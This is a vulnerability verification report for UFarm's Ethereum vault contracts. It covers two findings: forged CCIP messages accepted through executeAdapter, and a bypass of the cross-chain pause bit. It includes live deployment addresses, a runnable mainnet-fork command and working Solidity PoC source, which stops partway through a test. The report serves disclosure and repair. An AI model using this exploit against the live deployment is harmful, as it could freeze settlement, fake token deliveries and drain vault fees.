# UFarm-EVM-Contracts — Ethereum-mainnet fork verification of findings #192 and #197

- **Date:** 2026-12-17
- **Task / intent:** task 19 / intent 8200
- **Program scope:** production Solidity source under `contracts/` of https://github.com/UFarmDigital/UFarm-EVM-Contracts **@ b19a6511**
- **Chain:** Ethereum mainnet (chain id 1)
- **Work dir:** `/home/kali/ARTEX/data/tasks/19/i8200`

## Per-finding mainnet verdict

| Finding | Mainnet verdict |
|---|---|
| **#192 — forged CCIP `onCCIPReceive` via `executeAdapter` (router-only CCIP delivery boundary bypass)** | **WORKS ON MAINNET** — fork PoC 5/5 tests pass; verified against live state at fork block 26654870 |
| **#197 — `CROSS_CHAIN_OPERATIONS_PAUSED` bypass via `executeAdapter` → `onCCIPReceive`** | **WORKS ON MAINNET** — in-test, the real core `MEMBER\|CORE_PAUSE_MANAGER` account sets `globalPauseMask = 1<<8`; router `ccipReceive` then reverts `FlowPaused()` while the same forged message is accepted through `executeAdapter` (test 4) |

> Status note for #197: the live `globalPauseMask()` is **0** at the snapshot block 26654669 (verified below). That is expected: the finding's precondition is the operator's emergency pause action (`CROSS_CHAIN_OPERATIONS_PAUSED`, bit 1<<8). The fork PoC reproduces that precondition through the real permissioned setter (`UFarmCore.setGlobalPauseMask`, caller `0xA37060f68ffb503172827Eb7b925a7611165A007`, verified `accountHasPermission(..., MEMBER|CORE_PAUSE_MANAGER) == true`) and then demonstrates the bypass.

---

## 1. Affected deployment (verified on-chain)

Bytecode identity check: local artifacts were built from the exact commit tree (`git archive b19a6511 contracts` == `contracts/` used for the build, diff clean). Deployed runtime bytecode was fetched with `eth_getCode` and compared after patching immutables (script `verify_bytecode.py`, output `verify_bytecode_output.txt`):

| Contract | Address | Code size | Diff vs local b19a6511 build |
|---|---|---|---|
| UFarmCore implementation | `0xc32dc244B38da84a3fCf7fd2486Ec2dE58077753` | 15771 B | 64 bytes, all within last 256 B (CBOR metadata hash only) |
| UFarmVault implementation | `0x537D75f9f9BFee1F39dCBdf005A20663E892a88e` | 12696 B | 32 bytes, metadata only |
| VaultAdapterGatewayModule | `0x2d2Cf346Fd18eeb86717f4477313cE9721f03c5D` | 3475 B | 32 bytes, metadata only |
| CrossChainAdapter (wildcard) | `0xEc2D0fd251821048DbD1f2d7b3817e6aB16fcC52` | 14578 B | 32 bytes, metadata only |

`ALL_MATCH_METADATA_ONLY: True`

Deployed addresses used by the fork PoC:

- **UFarmCore proxy** `0xDEF157b807e372a86728F6C28c93fc851A01e4ca` (EIP-1967 impl slot → `0xc32dc244B38da84a3fCf7fd2486Ec2dE58077753`)
- **UFarmEscrow** `0xd65538aEf5d13068a34Ab22FB9519889fe164C28` (from prior discovery, unchanged)
- **Vault (PoC target)** `0x6B19Ff4C612DAa66Cd29dC2072D922396D924b98` (impl `0x537D...a88e`; EIP-1967)
- **Vault curator** `0x73730aBf890cB62308F97cc5D1F4803301e0fD5C`
- **Vault adapter gateway module** `0x2d2Cf346Fd18eeb86717f4477313cE9721f03c5D`
- **Wildcard CrossChainAdapter** `0xEc2D0fd251821048DbD1f2d7b3817e6aB16fcC52` (adapterId `keccak256("ufarm.adapter.cross-chain") = 0xbb944973a96662d813f257218489b801244388f73c2250ff205f5d3771b8cb9b`)
- **CCIP router** `0x80226fc0Ee2b096224EeAc085Bb9a8cba1146f7D`
- **crossChainToken** USDC `0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48`
- **crossChainFeeToken** LINK `0x514910771AF9Ca656af840dff83E8264EcF986CA`

Wildcard adapter registration evidence: core `VaultAdapterUpdated` log at block 25709310, tx `0x2783b582...` — adapterId `0xbb9449...`, vault `0x0`, adapter `0xEc2D...`; confirmed at runtime by `adapterForVault(adapterId, vault) == 0xEc2D...` (test 1).

---

## 2. Live cross-chain configuration and preconditions (eth_call snapshot, block 26654669)

Read with `rpc_state.py` (raw JSON in `onchain_state.json`):

- `accountingChainId()` = **1**
- `ccipSelectorForChain(42161)` = **4949039107694359620** (Arbitrum — the only configured chain selector)
  - all other tested chain ids return 0: 1, 10, 56, 137, 43114, 8453, 59144, 534352, 42220, 1284, 250, 100, 11155111, 421614
- `crossChainRouter()` = `0x80226fc0Ee2b096224EeAc085Bb9a8cba1146f7D`
- `crossChainToken()` = USDC; `crossChainFeeToken()` = LINK; `crossChainGasLimit()` = 600000
- `globalPauseMask()` = **0**; `navRequestCooldown()` = **600**
- `curatorPauseMask(0x73730aBf890cB62308F97cc5D1F4803301e0fD5C)` = **0**
- `adapterForVault(0xbb9449..., 0x6B19...)` = `0xEc2D0fd251821048DbD1f2d7b3817e6aB16fcC52`

Vault `0x6B19Ff4C612DAa66Cd29dC2072D922396D924b98` state at block 26654669:

- `crossChainState()` = `(state=0 (Idle), outboxExists=false)`
- `settlementAllowedAt()` = 1797004355 (< block timestamp 1797565955 → settlement allowed)
- `activeOracleRequestId()` = 0
- `isInvalidPrice()` = false
- `totalSupply()` = 7101975603592733022
- LINK balance = 98767241393741398 (0.098767241393741398 LINK → enough for the 0.066814882163439674 LINK CCIP fee)
- USDC balance = 2292981
- `permissionMask(0x2AB1aB42a102735B79DB03ff5fBBfA4fd63C414D)` =
  `14474011154664524427946373126085988481658748083205070504932198000989141204995`
  = bit 253 `MEMBER` | bit 0 `VAULT_ASSET_MANAGER` | bit 1 `VAULT_SETTLE_MANAGER`
  → a **real mainnet account** holding the exact minimum role `MEMBER | VAULT_ASSET_MANAGER` (no ADMIN/OWNER bits)
- `permissionMask(0xBEEF)` = 0 (negative control, test 5)

Core pause manager (used only in the #197 test): `0xA37060f68ffb503172827Eb7b925a7611165A007`
- `accountHasPermission(0xA370..., MEMBER | CORE_PAUSE_MANAGER)` = **true** (test 1 asserts it)
- grant evidence: core `PermissionUpdated` log at block 25716563, tx `0x71728ed9...`; a second holder `0xaa14D7C91935381CAD2c5eCe1e0E01b7AAdd7F77` at block 25717565 (`0x4348817a...`)

---

## 3. Root cause

### #192 — router-only CCIP delivery gate sits in a wrapper, not in the adapter

- `contracts/vault/modules/VaultAdapterGatewayModule.sol:59-75` — `ccipReceive()` is the router-gated entry: `VaultGuards.checkNotPaused(CROSS_CHAIN_OPERATIONS_PAUSED)` (L61), `msg.sender == core.crossChainRouter()` (L63-64), then `_delegateToVaultAdapter(CROSS_CHAIN_ADAPTER_ID, abi.encodeCall(ICrossChainAdapter.onCCIPReceive, (message)))` (L66-68).
- `contracts/vault/modules/VaultAdapterGatewayModule.sol:40-52` — `executeAdapter(adapterId, data)` requires only `MEMBER | VAULT_ASSET_MANAGER` (L43), `checkNotPaused(ADAPTER_EXECUTION_PAUSED)` (L44) and `requireOracleInactive()` (L101, inside `_delegateToVaultAdapter`), then **delegatecalls the same adapter with attacker-controlled calldata**.
- `contracts/adapters/CrossChainAdapter.sol:131` — `onCCIPReceive()` itself performs **no caller check and no pause check**; it trusts the gateway wrapper for router authentication. Its only checks are: codec decode, `routerMessage.sourceChainSelector == core.ccipSelectorForChain(_expectedImmediateSourceChainId(message, accountingChainId))`, `routerMessage.sender == abi.encode(address(this))`, `_isValidLocalDestination(...)` and `_validateDeliveredTokens(...)` — all satisfiable by the caller's own calldata.
- `contracts/libraries/CrossChainReducer.sol:7` — `accountingAction()` accepts a `TransferRequest` from any non-accounting `sourceChainId` whose CCIP selector is configured (here 42161), independent of whether the CCIP router ever delivered a message.

Therefore a vault `MEMBER | VAULT_ASSET_MANAGER` bypasses the contract-enforced router-only delivery boundary and drives the accounting-chain cross-chain state machine directly.

### #197 — `CROSS_CHAIN_OPERATIONS_PAUSED` enforced only on the router entry point

- `ccipReceive` (L61) calls `checkNotPaused(PauseMask.CROSS_CHAIN_OPERATIONS_PAUSED)`.
- `executeAdapter` (L44) calls only `checkNotPaused(PauseMask.ADAPTER_EXECUTION_PAUSED)`.
- `CrossChainAdapter.onCCIPReceive` (L131) has no pause check, while all four outbound adapter entries call `_checkCrossChainNotPaused` (`CrossChainAdapter.sol:60, 284, 335, 390`; helper at L411).
- So while the `CROSS_CHAIN_OPERATIONS_PAUSED` emergency bit (1<<8) is set, the same forged message is rejected on the router path (reverts `FlowPaused()`) but accepted — and can even dispatch an outbound CCIP message — through `executeAdapter`.

---

## 4. PoC — runnable mainnet-fork test

File: `proj/foundry/poc/I8200MainnetForkPoC.t.sol` (sha256 `2843960ada999131785d317abcf58c941832a1f1b3019cb2d249fd762ebc3baf`).
It imports only in-scope production sources (`contracts/interfaces/...`, `contracts/libraries/...`, `contracts/vault/UFarmVaultErrors.sol`) and uses a minimal Vm cheatcode interface — no forge-std dependency.

### Exact commands

```bash
# from a checkout of UFarm-EVM-Contracts at commit b19a6511:
#   mkdir -p foundry/poc && cp I8200MainnetForkPoC.t.sol foundry/poc/
# (the repo's own foundry.toml already sets src="contracts", test="foundry", solc 0.8.35)

forge test --fork-url https://ethereum-rpc.publicnode.com \
  --match-path foundry/poc/I8200MainnetForkPoC.t.sol -vv
```

This work dir ran the identical binary from `/home/kali/ARTEX/data/tasks/19/i8200/proj` (symlinked `contracts/`, `node_modules/` to the b19a6511 checkout).

### What the 5 tests do

1. `test_1_mainnetStatePreconditions` — asserts every live precondition from section 2 (accountingChainId=1, selector 42161 configured, adapter resolution, role holders, Idle state, oracle inactive, pause masks 0).
2. `test_2_192_forgedTransferRequest_viaExecuteAdapter` — `vm.prank(0x2AB1...); vault.executeAdapter(CROSS_CHAIN_ADAPTER_ID, onCCIPReceive(forged TransferRequest{source=42161,dest=1,nonce=1,amount=777e18}))` → state `AwaitingSatelliteCompletion(3)`, outbox dispatched via the live CCIP router (fee 0.066814882163439674 LINK), `settlementAllowedAt = type(uint256).max`, USDC unchanged.
3. `test_3_192_forgedTransferSent_phantomDelivery` — after step 2, a forged `TransferSent` (destTokenAmounts = [USDC, 777e18]) is accepted → state back to Idle, `settlementAllowedAt = block.timestamp + 600`, no USDC moved (phantom delivery).
4. `test_4_197_crossChainPaused_routerBlocked_executeAdapterBypass` — real pause manager sets `globalPauseMask = 1<<8`; `ccipReceive` called by the real router reverts `FlowPaused()`; the identical forged message via `executeAdapter` is accepted (state 3, outbox dispatched, settlement locked).
5. `test_5_outsider_cannot_executeAdapter` — an account with `permissionMask == 0` reverts `Unauthorized(address)`.

### Observed output (fork block 26654870, timestamp 1797568391)

```
Ran 5 tests for foundry/poc/I8200MainnetForkPoC.t.sol:I8200MainnetForkPoC
[PASS] test_1_mainnetStatePreconditions() (gas: 202667)
Logs:
  fork block number: 26654870

[PASS] test_2_192_forgedTransferRequest_viaExecuteAdapter() (gas: 536542)
Logs:
  fork block number: 26654870
  fork block timestamp: 1797568391
  settlementAllowedAt before: 1797004355
  LINK before: 98767241393741398
  LINK spent on CCIP fee: 66814882163439674
  state after: 3

[PASS] test_3_192_forgedTransferSent_phantomDelivery() (gas: 632066)
Logs:
  settlementAllowedAt after phantom delivery: 1797568991

[PASS] test_4_197_crossChainPaused_routerBlocked_executeAdapterBypass() (gas: 614206)
Logs:
  globalPauseMask after: 256
  state after executeAdapter while paused: 3
  settlementAllowedAt after executeAdapter while paused: 115792089237316195423570985008687907853269984665640564039457584007913129639935

[PASS] test_5_outsider_cannot_executeAdapter() (gas: 79671)
Suite result: ok. 5 passed; 0 failed; 0 skipped; finished in 11.62s (35.19s CPU time)

Ran 1 test suite in 11.62s (11.62s CPU time): 5 tests passed, 0 failed, 0 skipped (5 total tests)
```

Full verbatim output: `forge_test_output_final.txt`; call traces: `forge_trace_test2.txt`, `forge_trace_test34.txt`.

Key trace lines (test 2, fork block 26654870):

- `0xDEF1...::executeAdapter(0xbb94..., ...)` → delegatecall into gateway `0x2d2Cf...` → delegatecall into adapter `0xEc2D...` → `onCCIPReceive`
- `emit CrossChainOutboxQueued(targetChainId: 42161, messageType: 1 (TransferApproval), nonce: 1)`
- `0x80226fc0...::ccipSend(4949039107694359620, ...)` → `emit CCIPSendRequested(...)` messageId `0xacd6b21ac1dfbd4ea54221e72f82035d9e54bfce51000825487b3926ecfbe7f6`
- `emit CrossChainDispatchSucceeded(targetChainId: 42161, messageId: 0xacd6..., nonce: 1)`
- `settlementAllowedAt()` → `type(uint256).max` (`0xffff...ffff`)
- vault LINK balance after: `31952359230301724` (= 98767241393741398 − 66814882163439674)

Test 4 trace: `setGlobalPauseMask(256)` by `0xA370...` → `ccipReceive` by router reverts `FlowPaused()` → `executeAdapter` → `onCCIPReceive` accepted → state 3, outbox dispatched, `settlementAllowedAt = max`.

---

## 5. Impact (as demonstrated on the fork)

With a real `MEMBER | VAULT_ASSET_MANAGER` account (0x2AB1...):

- **Router-only CCIP delivery boundary bypassed (#192).** A fabricated `Any2EVMMessage` (claiming source chain 42161 via the configured selector 4949039107694359620 and `sender = abi.encode(vault)`) is accepted by `onCCIPReceive` without the CCIP router delivering anything.
- **State machine control:** the vault enters `AwaitingSatelliteCompletion`, queues and dispatches a real outbound CCIP `TransferApproval` through the live CCIP router (0.066814882163439674 LINK fee paid from the vault: balance 98767241393741398 → 31952359230301724), and `settlementAllowedAt` becomes `type(uint256).max` — `settleRequests()` / `onOracleNav()` then revert `ORACLE_COOLDOWN_ACTIVE` (settlement freeze) (VaultGuards.sol:50 `requireFinanceActive`).
- **Phantom delivery:** a second forged message (`TransferSent`, `destTokenAmounts=[USDC,777e18]`) is accepted with zero tokens actually transferred: emits `CrossChainTransferCompleted(..., deliveredAmount=777e18, nonce=1)`, clears the session to `Idle`, and re-anchors `settlementAllowedAt = block.timestamp + 600` (measured 1797568991 at block ts 1797568391). Instantly unlocks settlement early and with attacker-chosen timing.
- **#197:** with `CROSS_CHAIN_OPERATIONS_PAUSED` (1<<8) set by a real pause manager, the router path is correctly paused (`ccipReceive` → `FlowPaused()`), but the identical forged message via `executeAdapter` still executes: state 3, outbound `TransferApproval` dispatched, `settlementAllowedAt = max`.

Measured summary: 1 of 1 tested vaults affected (vault 0x6B19..., the selected `MEMBER|VAULT_ASSET_MANAGER`-holder vault); 1 forged message accepted on first attempt; 0 of 1 attempts blocked on the executeAdapter path while the pause bit was set; 1 CCIP message actually dispatched (messageId 0xacd6...); LINK spent 66814882163439674 wei; settlement lock set to max; state transitions Idle → AwaitingSatelliteCompletion → Idle.

---

## 6. Evidence files (all in this work dir)

- `proj/foundry/poc/I8200MainnetForkPoC.t.sol` — the fork PoC (full source in Appendix A)
- `forge_test_output_final.txt` — verbatim `forge test -vv` output (5/5 pass, block 26654870)
- `forge_trace_test2.txt` — `-vvvv` trace of test 2 (executeAdapter→onCCIPReceive→ccipSend→events→settlement max)
- `forge_trace_test34.txt` — `-vvvv` trace of tests 3–4 (phantom TransferSent; FlowPaused on router path)
- `onchain_state.json` — block 26654669 eth_call snapshot (core config, selectors, vault state, permission masks)
- `rpc_state.py` — script that produced the snapshot
- `verify_bytecode.py` / `verify_bytecode_output.txt` — deployed-vs-b19a6511 bytecode check
- `archive_logs_tx.json` — archive log tx hashes (permission grants, adapter registration; via eth.drpc.org)
- `refcheck/contracts` — `git archive b19a6511 contracts` used for the source-identity diff

On-chain anchor evidence:

- block 26654669 snapshot (`onchain_state.json`): accountingChainId 1; selector(42161)=4949039107694359620; globalPauseMask 0; vault state Idle; settlementAllowedAt 1797004355; permissionMask(0x2AB1...) bits 0,1,253
- PermissionUpdated txs: 0x71728ed9... (block 25716563, 0xA370...), 0x4348817a... (block 25717565, 0xaa14...)
- VaultAdapterUpdated tx: 0x2783b582... (block 25709310, wildcard cross-chain adapter 0xEc2D...)
- Fork run block 26654870 (ts 1797568391); CCIP messageId 0xacd6b21ac1dfbd4ea54221e72f82035d9e54bfce51000825487b3926ecfbe7f6

---

## 7. Recommended fix

1. **#192 — bind `onCCIPReceive` to the router path itself.** Do not let `executeAdapter` reach `onCCIPReceive`. Options: an allowlist of selector-routable adapter calls, or have `ccipReceive` pass an authenticated flag (e.g. a transient storage "in-router-delivery" marker) that `onCCIPReceive` requires, or restrict `executeAdapter` to a hard-coded set of non-delivery adapter entry points. The router gate must live in the code path that actually changes state, not only in a wrapper.
2. **#197 — enforce the pause bit on all inbound cross-chain paths.** Add `CROSS_CHAIN_OPERATIONS_PAUSED` check in `executeAdapter` when the target adapter is the cross-chain adapter (or inside `onCCIPReceive` via `_checkCrossChainNotPaused`, as the outbound entries already do).
3. Optional hardening: `onCCIPReceive` could ignore messages whose `sender` is not the mirrored vault and whose selector is not configured — already true — but the missing caller auth is the decisive gap.

---

## 8. Verdict details

### #192 — WORKS ON MAINNET

- Preconditions: all met on live mainnet: `accountingChainId=1`, `ccipSelectorForChain(42161)≠0` (4949039107694359620), wildcard `CrossChainAdapter` resolves via `adapterForVault`, a real `MEMBER|VAULT_ASSET_MANAGER` account exists (`0x2AB1...`, mask bits 0,1,253), vault is Idle with `activeOracleRequestId=0`, `globalPauseMask=0`, `curatorPauseMask=0`, vault holds 0.098767 LINK to pay the CCIP fee.
- Fork result: `executeAdapter` → `onCCIPReceive` accepted the fabricated `TransferRequest` (state → 3), dispatched a real CCIP message through the live router, locked settlement to `type(uint256).max`; a second forged `TransferSent` cleared the session with a phantom 777e18 USDC delivery and re-anchored settlement to `now+600`. Tests 2, 3, 5 pass.
- No failure mode observed. **WORKS ON MAINNET.**

### #197 — WORKS ON MAINNET (pause precondition reproduced in-test)

- The live `globalPauseMask` is 0; the finding applies to the emergency state where an operator sets `CROSS_CHAIN_OPERATIONS_PAUSED`.
- In the fork test, a real account holding `MEMBER|CORE_PAUSE_MANAGER` (`0xA37060f6...`, permission verified by `accountHasPermission`) called `UFarmCore.setGlobalPauseMask(1<<8)`; `globalPauseMask` became 256. The router path (`vf.ccipReceive` pranked as `0x80226fc0...`) reverted `FlowPaused()`, while the same forged message through `executeAdapter` was accepted (state 3, outbox dispatched, settlement locked to max). Test 4 passes.
- **WORKS ON MAINNET** under its stated precondition.

---

## Appendix A — full PoC source (`I8200MainnetForkPoC.t.sol`)


```solidity
// SPDX-License-Identifier: BUSL-1.1
pragma solidity 0.8.35;

import {CCIPClient} from "../../contracts/interfaces/ccip/ICCIPRouter.sol";
import {ICrossChainAdapter} from "../../contracts/interfaces/ICrossChainAdapter.sol";
import {CrossChainCodec} from "../../contracts/libraries/CrossChainCodec.sol";
import {CrossChainTypes} from "../../contracts/libraries/CrossChainTypes.sol";
import {PauseMask} from "../../contracts/libraries/PauseMask.sol";
import {Permissions} from "../../contracts/libraries/Permissions.sol";
import {IUFarmVaultErrors} from "../../contracts/vault/UFarmVaultErrors.sol";

interface Vm {
    struct Log {
        bytes32[] topics;
        bytes data;
        address emitter;
    }

    function prank(address msgSender) external;
    function recordLogs() external;
    function getRecordedLogs() external returns (Log[] memory);
}

interface ICoreFork {
    function accountingChainId() external view returns (uint64);
    function ccipSelectorForChain(uint64 chainId) external view returns (uint64);
    function crossChainRouter() external view returns (address);
    function crossChainToken() external view returns (address);
    function crossChainFeeToken() external view returns (address);
    function crossChainGasLimit() external view returns (uint256);
    function globalPauseMask() external view returns (uint256);
    function navRequestCooldown() external view returns (uint256);
    function adapterForVault(bytes32 adapterId, address vault) external view returns (address);
    function accountHasPermission(address account, uint256 requiredMask) external view returns (bool);
    function curatorPauseMask(address curator) external view returns (uint256);
    function setGlobalPauseMask(uint256 newMask) external;
}

interface IVaultFork {
    function executeAdapter(bytes32 adapterId, bytes calldata data) external;
    function ccipReceive(CCIPClient.Any2EVMMessage calldata message) external;
    function permissionMask(address account) external view returns (uint256);
    function crossChainState() external view returns (uint8 state, bool outboxExists);
    function settlementAllowedAt() external view returns (uint256);
    function activeOracleRequestId() external view returns (uint256);
    function curator() external view returns (address);
    function isInvalidPrice() external view returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IERC20Fork {
    function balanceOf(address account) external view returns (uint256);
}

/// @notice Ethereum-mainnet fork verification of UFarm findings #192 and #197
///         (intent 8200, task 19). Run with:
///         forge test --fork-url $ETH_RPC_URL --match-path foundry/poc/I8200MainnetForkPoC.t.sol -vv
contract I8200MainnetForkPoC {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    // ---- Verified live Ethereum-mainnet UFarm deployment (block ~26654669) ----
    address constant CORE = 0xDEF157b807e372a86728F6C28c93fc851A01e4ca;
    address constant VAULT = 0x6B19Ff4C612DAa66Cd29dC2072D922396D924b98;
    address constant CURATOR = 0x73730aBf890cB62308F97cc5D1F4803301e0fD5C;
    // Real vault account holding MEMBER | VAULT_ASSET_MANAGER (mask bits 0,1,253)
    address constant HOLDER = 0x2AB1aB42a102735B79DB03ff5fBBfA4fd63C414D;
    // Real core account holding MEMBER | CORE_PAUSE_MANAGER (seen in PermissionUpdated logs)
    address constant PAUSE_MANAGER = 0xA37060f68ffb503172827Eb7b925a7611165A007;
    address constant ROUTER = 0x80226fc0Ee2b096224EeAc085Bb9a8cba1146f7D;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant LINK = 0x514910771AF9Ca656af840dff83E8264EcF986CA;
    address constant CROSS_CHAIN_ADAPTER = 0xEc2D0fd251821048DbD1f2d7b3817e6aB16fcC52;

    bytes32 constant CROSS_CHAIN_ADAPTER_ID =
        0xbb944973a96662d813f257218489b801244388f73c2250ff205f5d3771b8cb9b; // keccak256("ufarm.adapter.cross-chain")
    uint64 constant ARBITRUM_CHAIN_ID = 42161;
    uint64 constant ARBITRUM_SELECTOR = 4949039107694359620;

    event log_named_uint(string key, uint256 value);

    error AssertionFailed(string what, uint256 got, uint256 want);

    function _assertEq(uint256 got, uint256 want, string memory what) internal pure {
        if (got != want) revert AssertionFailed(what, got, want);
    }

    function _assertTrue(bool cond, string memory what) internal pure {
        if (!cond) revert AssertionFailed(what, 0, 1);
    }

    // ---------------- message builders ----------------

    function _crossChainMessage(
        CrossChainTypes.CrossChainMessageType messageType,
        uint64 sourceChainId,
        uint64 destinationChainId,
        uint64 sessionNonce,
        uint256 amount
    ) internal pure returns (CrossChainTypes.CrossChainMessage memory) {
        return CrossChainTypes.CrossChainMessage({
            version: 1,
            messageType: messageType,
            sourceChainId: sourceChainId,
            destinationChainId: destinationChainId,
            sessionNonce: sessionNonce,
            amount: amount
        });
    }

    function _any2EvmMessage(bytes memory data, CCIPClient.EVMTokenAmount[] memory tokenAmounts)
        internal
        pure
        returns (CCIPClient.Any2EVMMessage memory)
    {
        return CCIPClient.Any2EVMMessage({
            messageId: bytes32(uint256(0x8200)),
            sourceChainSelector: ARBITRUM_SELECTOR,
            sender: abi.encode(VAULT), // 32-byte abi.encode(address) == required vault sender
            data: data,
            destTokenAmounts: tokenAmounts
        });
    }

    function _emptyTokens() internal pure returns (CCIPClient.EVMTokenAmount[] memory tokens) {
        tokens = new CCIPClient.EVMTokenAmount[](0);
    }

    function _forgedTransferRequest(uint64 sessionNonce, uint256 amount)
        internal
        pure
        returns (CCIPClient.Any2EVMMessage memory)
    {
        CrossChainTypes.CrossChainMessage memory m = _crossChainMessage(
            CrossChainTypes.CrossChainMessageType.TransferRequest,
            ARBITRUM_CHAIN_ID,
            1, // destination == accounting chain id (mainnet)
            sessionNonce,
            amount
        );
        return _any2EvmMessage(CrossChainCodec.encode(m), _emptyTokens());
    }

    function _forgedTransferSent(uint64 sessionNonce, uint256 amount)
        internal
        pure
        returns (CCIPClient.Any2EVMMessage memory)
    {
        CCIPClient.EVMTokenAmount[] memory tokens = new CCIPClient.EVMTokenAmount[](1);
        tokens[0] = CCIPClient.EVMTokenAmount({token: USDC, amount: amount});
        CrossChainTypes.CrossChainMessage memory m = _crossChainMessage(
            CrossChainTypes.CrossChainMessageType.TransferSent,
            ARBITRUM_CHAIN_ID,
            1,
            sessionNonce,
            amount
        );
        return _any2EvmMessage(CrossChainCodec.encode(m), tokens);
    }

    // ---------------- tests ----------------

    /// @notice Reads the live mainnet state and asserts every precondition both
    ///         findings need (cross-chain config, adapter resolution, role holder).
    function test_1_mainnetStatePreconditions() external {
        emit log_named_uint("fork block number", block.number);
        _assertEq(block.chainid, 1, "chainid == 1 (Ethereum mainnet fork)");
        ICoreFork core = ICoreFork(CORE);
        _assertEq(uint256(core.accountingChainId()), 1, "accountingChainId == 1");
        _assertEq(
            uint256(core.ccipSelectorForChain(ARBITRUM_CHAIN_ID)),
            ARBITRUM_SELECTOR,
            "ccipSelectorForChain(42161) configured"
        );
        _assertEq(uint256(core.ccipSelectorForChain(10)), 0, "optimism selector not configured");
        _assertEq(uint256(uint160(core.crossChainRouter())), uint256(uint160(ROUTER)), "crossChainRouter");
        _assertEq(uint256(uint160(core.crossChainToken())), uint256(uint160(USDC)), "crossChainToken USDC");
        _assertEq(uint256(uint160(core.crossChainFeeToken())), uint256(uint160(LINK)), "crossChainFeeToken LINK");
        _assertEq(core.crossChainGasLimit(), 600000, "crossChainGasLimit 600000");
        _assertEq(core.globalPauseMask(), 0, "globalPauseMask == 0");
        _assertEq(core.curatorPauseMask(CURATOR), 0, "curatorPauseMask == 0");
        _assertEq(
            uint256(uint160(core.adapterForVault(CROSS_CHAIN_ADAPTER_ID, VAULT))),
            uint256(uint160(CROSS_CHAIN_ADAPTER)),
            "cross-chain adapter resolves to wildcard 0xEc2D..."
        );

        IVaultFork vault = IVaultFork(VAULT);
        _assertEq(uint256(uint160(vault.curator())), uint256(uint160(CURATOR)), "vault curator");
        _assertEq(vault.activeOracleRequestId(), 0, "no active oracle request");
        _assertEq(vault.isInvalidPrice() ? 1 : 0, 0, "not latched on invalid price");
        (uint8 state, bool outboxExists) = vault.crossChainState();
        _assertEq(state, 0, "cross-chain state Idle");
        _assertEq(outboxExists ? 1 : 0, 0, "no outbox");
        _assertTrue(vault.settlementAllowedAt() < block.timestamp, "settlement allowed now");

        uint256 required = Permissions.MEMBER | Permissions.VAULT_ASSET_MANAGER;
        _assertEq(vault.permissionMask(HOLDER) & required, required, "HOLDER has MEMBER | VAULT_ASSET_MANAGER");
        uint256 pauseReq = Permissions.MEMBER | Permissions.CORE_PAUSE_MANAGER;
        _assertTrue(core.accountHasPermission(PAUSE_MANAGER, pauseReq), "PAUSE_MANAGER has MEMBER | CORE_PAUSE_MANAGER");
    }

    /// @notice FINDING #192 on mainnet: a real vault MEMBER|VAULT_ASSET_MANAGER bypasses the
    ///         router-only CCIP delivery boundary by calling executeAdapter -> onCCIPReceive
    ///         with a fabricated TransferRequest. The accounting vault accepts it, dispatches a
    ///         real CCIP TransferApproval message through the CCIP router, and locks settlement
    ///         (settlementAllowedAt = type(uint256).max).
    function test_2_192_forgedTransferRequest_viaExecuteAdapter() external {
        IVaultFork vault = IVaultFork(VAULT);

        emit log_named_uint("fork block number", block.number);
        emit log_named_uint("fork block timestamp", block.timestamp);

        uint256 linkBefore = IERC20Fork(LINK).balanceOf(VAULT);
        uint256 usdcBefore = IERC20Fork(USDC).balanceOf(VAULT);
        uint256 sAABefore = vault.settlementAllowedAt();
        emit log_named_uint("settlementAllowedAt before", sAABefore);
        emit log_named_uint("LINK before", linkBefore);

        CCIPClient.Any2EVMMessage memory forged = _forgedTransferRequest(1, 777e18);

        vm.recordLogs();
        vm.prank(HOLDER);
        vault.executeAdapter(
            CROSS_CHAIN_ADAPTER_ID,
            abi.encodeCall(ICrossChainAdapter.onCCIPReceive, (forged))
        );
        Vm.Log[] memory logs = vm.getRecordedLogs();

        (uint8 state, bool outboxExists) = vault.crossChainState();
        _assertEq(state, 3, "state == AwaitingSatelliteCompletion (forged request accepted)");
        _assertEq(outboxExists ? 1 : 0, 0, "outbox dispatched and deleted");
        _assertEq(vault.settlementAllowedAt(), type(uint256).max, "settlement locked permanently (max)");
        _assertTrue(linkBefore > IERC20Fork(LINK).balanceOf(VAULT), "CCIP fee paid from vault LINK");
        _assertEq(IERC20Fork(USDC).balanceOf(VAULT), usdcBefore, "no USDC moved");

        emit log_named_uint("LINK spent on CCIP fee", linkBefore - IERC20Fork(LINK).balanceOf(VAULT));
        emit log_named_uint("state after", state);

        _assertEq(_countTopic(logs, keccak256("CrossChainOutboxQueued(uint64,uint8,uint64)")), 1, "outbox queued event");
        _assertEq(
            _countTopic(logs, keccak256("CrossChainDispatchSucceeded(uint64,bytes32,uint64)")),
            1,
            "dispatch succeeded event"
        );
    }

    /// @notice FINDING #192 on mainnet (full sequence): after the forged TransferRequest is
    ///         accepted, a second forged message (TransferSent) with a fabricated
    ///         destTokenAmounts entry makes the accounting vault complete the session and
    ///         re-anchor settlement at block.timestamp + navRequestCooldown (600 s), even
    ///         though no token ever moved (phantom delivery).
    function test_3_192_forgedTransferSent_phantomDelivery() external {
        IVaultFork vault = IVaultFork(VAULT);

        uint256 usdcBefore = IERC20Fork(USDC).balanceOf(VAULT);

        // Step 1: forged TransferRequest (same as test_2)
        CCIPClient.Any2EVMMessage memory forgedReq = _forgedTransferRequest(1, 777e18);
        vm.prank(HOLDER);
        vault.executeAdapter(CROSS_CHAIN_ADAPTER_ID, abi.encodeCall(ICrossChainAdapter.onCCIPReceive, (forgedReq)));

        (uint8 state1, bool outbox1) = vault.crossChainState();
        _assertEq(state1, 3, "state AwaitingSatelliteCompletion after forged request");
        _assertEq(outbox1 ? 1 : 0, 0, "outbox dispatched");

        // Step 2: forged TransferSent claiming 777e18 phantom USDC delivered on this chain
        CCIPClient.Any2EVMMessage memory forgedSent = _forgedTransferSent(1, 777e18);
        vm.prank(HOLDER);
        vault.executeAdapter(CROSS_CHAIN_ADAPTER_ID, abi.encodeCall(ICrossChainAdapter.onCCIPReceive, (forgedSent)));

        (uint8 state2, bool outbox2) = vault.crossChainState();
        _assertEq(state2, 0, "state Idle after forged TransferSent");
        _assertEq(outbox2 ? 1 : 0, 0, "no outbox");
        _assertEq(vault.settlementAllowedAt(), block.timestamp + 600, "settlement re-anchored to now + cooldown");
        _assertEq(IERC20Fork(USDC).balanceOf(VAULT), usdcBefore, "phantom delivery: no USDC moved");
